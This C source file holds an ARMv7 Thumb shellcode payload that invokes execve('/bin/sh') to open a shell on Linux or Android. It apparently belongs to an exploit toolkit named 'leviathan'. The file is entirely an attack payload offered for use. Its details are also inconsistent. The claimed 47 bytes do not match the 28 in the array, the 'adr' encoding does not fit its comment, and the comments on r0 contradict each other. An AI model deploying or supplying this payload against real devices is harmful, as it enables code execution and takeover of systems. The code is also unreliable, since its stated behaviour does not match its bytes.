/*
 * ARMv7 (32-bit Thumb) execve("/bin/sh") shellcode
 * 47 bytes — works on Linux/Android ARM7 in Thumb mode
 */
#include "../include/leviathan.h"

const u8 payload_armv7[] = {
    /* .thumb */
    /* mov r0, #0 */        /* arg1: filename path = NULL (we use execve with path on stack) */
    0x4F, 0xF0, 0x00, 0x00,
    /* adr r0, pc+32 (binsh string) */
    0x00, 0xA0,
    /* mov r1, #0 */         /* arg2: argv = NULL */
    0x4F, 0xF0, 0x00, 0x01,
    /* mov r2, #0 */         /* arg3: envp = NULL */
    0x4F, 0xF0, 0x00, 0x02,
    /* mov r7, #11 */        /* syscall: execve */
    0x4F, 0xF0, 0x0B, 0x07,
    /* svc #0 */
    0x00, 0xDF,
    /* .ascii "/bin/sh\0" */
    0x2F, 0x62, 0x69, 0x6E,
    0x2F, 0x73, 0x68, 0x00
};
